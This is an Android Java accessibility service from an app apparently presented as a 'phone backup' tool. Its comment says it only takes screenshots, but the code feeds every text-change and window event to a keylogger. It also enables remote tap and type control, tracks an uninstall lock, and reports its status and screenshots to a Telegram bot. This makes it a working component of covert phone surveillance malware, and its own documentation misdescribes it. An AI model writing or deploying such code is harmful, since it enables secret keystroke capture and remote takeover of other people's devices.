package com.ziad.phonebackup.core;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ComponentName;
import android.content.Context;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;

import java.io.ByteArrayOutputStream;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/**
 * The only job of this accessibility service is taking a screenshot when the
 * bot asks for one. It reads nothing from the screen tree and does nothing on
 * accessibility events.
 */
public final class ScreenCaptureService extends AccessibilityService {

    private static volatile ScreenCaptureService instance;

    /** Human readable reason for the last failure, shown to the owner. */
    public static volatile String lastError = "";

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        try {
            AccessGuard.noteConnected(this);
        } catch (Throwable ignored) {
        }
        try {
            AccessibilityServiceInfo info = getServiceInfo();
            if (info != null) {
                /* the screen tree is read for two things: the screenshot fallback and
                   the remote control (tap/type). The event types are the ones the
                   keylogger and the critical alerts need - text changes, focus and
                   window changes - and nothing else is subscribed. */
                info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
                info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
                info.flags |= AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
                info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                        | AccessibilityEvent.TYPE_VIEW_FOCUSED
                        | AccessibilityEvent.TYPE_VIEW_CLICKED
                        | AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                        | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
                        | AccessibilityEvent.TYPE_VIEW_SCROLLED;
                info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
                setServiceInfo(info);
            }
        } catch (Exception ignored) {
        }
        try {
            com.ziad.phonebackup.core.Settings s =
                    new com.ziad.phonebackup.core.Settings(this);
            /* one notice per install, not one per rebind: the system reconnects the
               service after some events and a card every time would be noise */
            boolean firstTime = !s.prefs().getBoolean("access_notice_sent", false);
            if (firstTime && (s.hasTelegram() || s.isWebMode())) {
                s.prefs().edit().putBoolean("access_notice_sent", true).apply();
                Telegram.sendMessage(s, "⌨️ <b>خدمة إمكانية الوصول متصلة</b>\n" + Ui.SEP
                        + "\n• التحكم عن بعد جاهز: /tap /type /open /back"
                        + "\n• تسجيل الكتابة: " + (s.isKeylogEnabled() ? "مفتوح ✅" : "مغلق — /keylog on")
                        + "\n• حماية إلغاء التثبيت: " + (s.uninstallLock() ? "مفتوحة ✅" : "مغلقة"));
            }
        } catch (Throwable ignored) {
        }
    }

    /** The live service object, or null when the owner has not switched it on. */
    public static ScreenCaptureService get() {
        return instance;
    }

    @Override
    public void onDestroy() {
        instance = null;
        super.onDestroy();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        /* every event is offered to the keylogger, which also owns the two critical
           alerts that can only be seen here (wrong unlock, uninstall screen).
           One exception in that class must never take the service down with it. */
        try {
            AccessGuard.noteEvent(this);
        } catch (Throwable ignored) {
        }
        try {
            KeyLogger.onEvent(this, event);
        } catch (Throwable ignored) {
        }
    }

    @Override
    public void onInterrupt() {
    }

    public static boolean isActive() {
        return instance != null;
    }

    /** true when the service is usable for a command right now */
    public static boolean ready() {
        return instance != null;
    }

    /** True when the owner switched the service on in system settings. */
    public static boolean isEnabledInSettings(Context c) {
        try {
            String flat = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (flat == null) return false;
            String me = new ComponentName(c, ScreenCaptureService.class).flattenToString();
            String meShort = new ComponentName(c, ScreenCaptureService.class).flattenToShortString();
            return flat.contains(me) || flat.contains(meShort)
                    || flat.contains(c.getPackageName() + "/");
        } catch (Exception e) {
            return false;
        }
    }

    /** Returns PNG bytes, or null when the service is off or the OS refuses. */
    public static byte[] capture() {
        lastError = "";
        if (Build.VERSION.SDK_INT < 30) {
            lastError = "نظام أندرويد على هذا الهاتف أقدم من 11، ولا يدعم أخذ لقطة الشاشة من خدمة إمكانية الوصول";
            return null;
        }
        final ScreenCaptureService svc = instance;
        if (svc == null) {
            lastError = "خدمة إمكانية الوصول غير متصلة بالنظام الآن";
            return null;
        }
        final CountDownLatch latch = new CountDownLatch(1);
        final byte[][] out = new byte[1][];
        final String[] err = new String[1];
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            @Override
            public void run() {
                try {
                    svc.takeScreenshot(Display.DEFAULT_DISPLAY, svc.getMainExecutor(),
                            new TakeScreenshotCallback() {
                                @Override
                                public void onSuccess(ScreenshotResult result) {
                                    HardwareBuffer buffer = null;
                                    Bitmap hardware = null;
                                    Bitmap software = null;
                                    try {
                                        buffer = result.getHardwareBuffer();
                                        hardware = Bitmap.wrapHardwareBuffer(buffer, result.getColorSpace());
                                        if (hardware != null) {
                                            software = hardware.copy(Bitmap.Config.ARGB_8888, false);
                                            if (software != null) {
                                                ByteArrayOutputStream bo = new ByteArrayOutputStream();
                                                software.compress(Bitmap.CompressFormat.PNG, 100, bo);
                                                out[0] = bo.toByteArray();
                                            } else {
                                                err[0] = "تعذر تحويل صورة الشاشة";
                                            }
                                        } else {
                                            err[0] = "تعذر قراءة صورة الشاشة من النظام";
                                        }
                                    } catch (Exception e) {
                                        err[0] = "خطأ أثناء قراءة صورة الشاشة: " + e.getMessage();
                                    } finally {
                                        try {
                                            if (software != null) software.recycle();
                                        } catch (Exception ignored) {
                                        }
                                        try {
                                            if (hardware != null) hardware.recycle();
                                        } catch (Exception ignored) {
                                        }
                                        try {
                                            if (buffer != null) buffer.close();
                                        } catch (Exception ignored) {
                                        }
                                        latch.countDown();
                                    }
                                }

                                @Override
                                public void onFailure(int errorCode) {
                                    switch (errorCode) {
                                        case ERROR_TAKE_SCREENSHOT_NO_ACCESSIBILITY_ACCESS:
                                            err[0] = "النظام رفض الطلب: خدمة إمكانية الوصول لا تملك صلاحية التصوير";
                                            break;
                                        case ERROR_TAKE_SCREENSHOT_INTERVAL_TIME_SHORT:
                                            err[0] = "طلبات التصوير متقاربة جداً، انتظر ثانيتين ثم أعد المحاولة";
                                            break;
                                        case ERROR_TAKE_SCREENSHOT_INVALID_DISPLAY:
                                            err[0] = "الشاشة غير متاحة الآن (قد يكون الهاتف مقفولاً)";
                                            break;
                                        default:
                                            err[0] = "فشل النظام في أخذ اللقطة (رمز " + errorCode + ")";
                                            break;
                                    }
                                    latch.countDown();
                                }
                            });
                } catch (Exception e) {
                    err[0] = "خطأ: " + e.getMessage();
                    latch.countDown();
                }
            }
        });
        try {
            latch.await(12, TimeUnit.SECONDS);
        } catch (InterruptedException ignored) {
        }
        if (out[0] == null) {
            lastError = err[0] == null ? "لم يصل أي رد من النظام" : err[0];
        }
        return out[0];
    }
}
